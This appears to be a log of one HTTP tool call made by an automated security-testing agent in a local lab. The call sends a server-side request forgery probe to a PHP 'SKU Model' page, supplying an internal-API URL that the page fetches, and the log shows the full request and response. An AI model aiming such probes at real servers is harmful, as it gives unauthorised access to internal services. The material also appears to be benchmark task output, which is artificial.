# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-2
- **Identifier**: ssrf_sku_process_data_param_pr
- **Call ID**: 3KukX73q32kvTL9pWjf9RTMxZaH

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=http://127.0.0.1:4455/sku_process?data=VAL123
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (313 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 63
Content-Type: application/x-www-form-urlencoded

url=http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Fdata%3DVAL123
[info] remote 127.0.0.1:8081 is open
[info] dns: 186ns, connect: 153.876µs, server: 28.874439ms, total: 29.489103ms
[info] response: HTTP/1.1 200 OK (body size: 629)
[info] request packet [size:313] saved to /home/djx/yakit-projects/temp/http-request-2758454846.txt
[info] response packet [size:827] saved to /home/djx/yakit-projects/temp/http-response-868355997.txt
[info] response packet (827 bytes):
HTTP/1.1 200 OK
Date: Tue, 15 Dec 2026 13:01:16 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 629

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/sku_process?data=VAL123" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.19.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            {"status":"failure","message":"No data received."}
        </div>
    

</body>
</html>

``````````

## STDERR

(empty)
